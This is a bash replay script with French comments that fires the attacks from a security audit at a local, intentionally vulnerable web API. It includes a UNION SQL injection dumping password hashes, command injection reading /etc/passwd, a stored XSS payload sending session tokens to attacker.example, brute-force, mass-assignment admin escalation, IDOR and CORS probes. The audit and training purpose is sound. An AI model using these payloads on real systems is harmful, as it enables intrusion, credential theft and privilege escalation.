#!/usr/bin/env bash
# Rejoue toutes les attaques documentées dans SECURITY_AUDIT.md contre l'API locale.
# Préreq : backend lancé sur http://localhost:4000 sur la branche vulnerable, et `jq` installé.
#
# Usage :  bash screenshots/replay.sh

set -uo pipefail

API="${API:-http://localhost:4000}"

bar() { printf '\n\033[1;34m========== %s ==========\033[0m\n' "$1"; }
fail() { printf '\033[1;31m[!] %s\033[0m\n' "$1"; }
ok()   { printf '\033[1;32m[+] %s\033[0m\n' "$1"; }

# ── Récupération des tokens
bar "Login user1 + admin"
USER1_TOKEN=$(curl -fsS -X POST "$API/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"user1@test.local","password":"Password123!"}' | jq -r .token)
ADMIN_TOKEN=$(curl -fsS -X POST "$API/api/auth/login" \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@test.local","password":"Admin123!"}' | jq -r .token)

[ -n "$USER1_TOKEN" ] && [ "$USER1_TOKEN" != "null" ] && ok "USER1 token OK" || { fail "Login user1 failed"; exit 1; }
[ -n "$ADMIN_TOKEN" ] && [ "$ADMIN_TOKEN" != "null" ] && ok "ADMIN token OK" || { fail "Login admin failed"; exit 1; }

# ── V1 — IDOR
bar "V1 — IDOR (GET /api/orders/2 en tant que user1)"
curl -sS "$API/api/orders/2" -H "Authorization: Bearer $USER1_TOKEN" | jq '{id,userId,title,user:{email:.user.email}}'

# ── V2 — Broken Access Control
bar "V2 — Lister tous les users en tant que user1"
curl -sS "$API/api/users" -H "Authorization: Bearer $USER1_TOKEN" | jq '[.[] | {id,email,role,isAdmin}]'

# ── V3 — SQL Injection
bar "V3 — SQL Injection (UNION exfil User)"
curl -sS -G --data-urlencode "q=' UNION SELECT id, email, passwordHash, role, '0', null FROM User -- " \
  "$API/api/search" -H "Authorization: Bearer $USER1_TOKEN" | jq

# ── V4 — Command Injection
bar "V4 — Command Injection (ping ; cat /etc/passwd)"
curl -sS -X POST "$API/api/diagnostic/ping" \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"host":"127.0.0.1; cat /etc/passwd"}' | jq '{command, output: (.output | .[0:300])}'

# ── V5 — XSS Stored (stockage du payload, le rendu se vérifie au navigateur)
bar "V5 — XSS Stored (POST commentaire piégé sur l'ordre 1)"
curl -sS -X POST "$API/api/orders/1/comments" \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"content":"<img src=x onerror=\"fetch(\\\"http://attacker.example/steal?t=\\\"+localStorage.getItem(\\\"garagehub_token\\\"))\">"}' | jq

# ── V6 — Auth faible : user enumeration
bar "V6.A — User enumeration (email existant vs inexistant)"
echo "→ admin@test.local / WRONG :"
curl -sS -X POST "$API/api/auth/login" -H 'Content-Type: application/json' \
  -d '{"email":"admin@test.local","password":"WRONG"}' | jq
echo "→ ghost@x.com / WRONG :"
curl -sS -X POST "$API/api/auth/login" -H 'Content-Type: application/json' \
  -d '{"email":"ghost@x.com","password":"WRONG"}' | jq

# ── V6.B — Brute force (pas de rate limit)
bar "V6.B — 15 tentatives de login (vulnerable : aucun 429 ; secure : 429 après 10)"
for i in $(seq 1 15); do
  printf "  attempt %2d → " "$i"
  curl -sS -o /dev/null -w '%{http_code}\n' -X POST "$API/api/auth/login" \
    -H 'Content-Type: application/json' \
    -d "{\"email\":\"admin@test.local\",\"password\":\"x$i\"}"
done

# ── V7 — Mass Assignment
bar "V7 — Mass Assignment : auto-promotion admin via PUT /api/auth/me"
curl -sS -X PUT "$API/api/auth/me" \
  -H "Authorization: Bearer $USER1_TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"displayName":"User1","isAdmin":true,"role":"admin"}' | jq '{id,email,role,isAdmin}'

# ── V8 — Information Disclosure
bar "V8.A — Stack trace via /api/debug/error"
curl -sS "$API/api/debug/error" | jq '{name,message,stack: (.stack // "" | .[0:200]), cwd, node}'

bar "V8.B — Config interne via /api/config/public"
curl -sS "$API/api/config/public" | jq

bar "V8.C — Détail d'erreur middleware auth"
curl -sS "$API/api/auth/me" -H 'Authorization: Bearer not_a_jwt' | jq

# ── V10 — CORS dangereux
bar "V10 — CORS (origin: attacker.example)"
curl -sSI "$API/api/health" -H 'Origin: https://attacker.example' \
  | grep -iE 'access-control-allow|HTTP/'

echo ""
ok "Replay terminé. Cf. SECURITY_AUDIT.md pour l'analyse complète."
